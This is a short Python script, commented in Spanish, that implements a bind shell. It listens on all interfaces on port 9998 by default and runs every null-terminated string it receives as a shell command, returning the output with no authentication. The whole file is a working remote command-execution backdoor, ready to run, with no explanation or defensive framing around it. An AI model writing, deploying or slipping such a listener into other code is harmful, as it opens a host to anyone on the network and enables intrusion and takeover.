#!/usr/bin/env python3
"""Binder 9998: recibe comando NULL-terminated, lo ejecuta, devuelve stdout+stderr."""
import socket, subprocess

s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", int(__import__("sys").argv[1]) if len(__import__("sys").argv)>1 else 9998))
s.listen(4)
while True:
    c, _ = s.accept()
    try:
        buf = b""
        while not buf.endswith(b"\x00"):
            buf += c.recv(65536)
        p = subprocess.run(buf[:-1], shell=True, capture_output=True, timeout=60)
        c.sendall(p.stdout + p.stderr)
    except Exception as e:
        try: c.sendall(repr(e).encode())
        except OSError: pass
    finally:
        c.close()
